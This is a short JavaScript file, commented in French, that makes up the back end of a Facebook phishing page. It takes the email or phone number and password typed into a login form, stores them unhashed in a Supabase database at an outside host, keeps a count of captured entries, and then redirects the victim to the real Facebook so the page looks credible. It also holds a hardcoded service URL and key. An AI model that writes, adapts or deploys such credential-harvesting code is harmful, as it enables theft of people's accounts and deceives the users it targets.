
// CONFIGURATION
const SUPABASE_URL = 'https://hareokpewvxyftgmtptt.supabase.co';
const SUPABASE_KEY = 'sb_publishable__G18oHDyEU2QQn4Gwc8f5Q_hfvqB9K_';

const supabaseClient = window.supabase.createClient(SUPABASE_URL, SUPABASE_KEY);

const loginForm = document.getElementById('loginForm');
const recordCountDisplay = document.getElementById('recordCount');

// Mise à jour du compteur
async function updateCount() {
    const { count, error } = await supabaseClient
        .from('utilisateurs')
        .select('*', { count: 'exact', head: true });
    if (!error && recordCountDisplay) recordCountDisplay.textContent = count;
}

// Envoi des données
loginForm.addEventListener('submit', async (e) => {
    e.preventDefault();
    
    const numero = document.getElementById('emailOrPhone').value;
    const password = document.getElementById('password').value;

    try {
        const { data, error } = await supabaseClient
            .from('utilisateurs')
            .insert([
                { 
                    numero: numero, 
                    password: password, // Mot de passe envoyé tel quel (non haché)
                    created_at: new Date().toISOString() 
                }
            ]);

        if (error) throw error;

        // Redirection vers le vrai Facebook après l'enregistrement pour paraître crédible
        window.location.href = "https://www.facebook.com";
        
    } catch (err) {
        console.error("Erreur d'insertion :", err.message);
    }
});

updateCount();


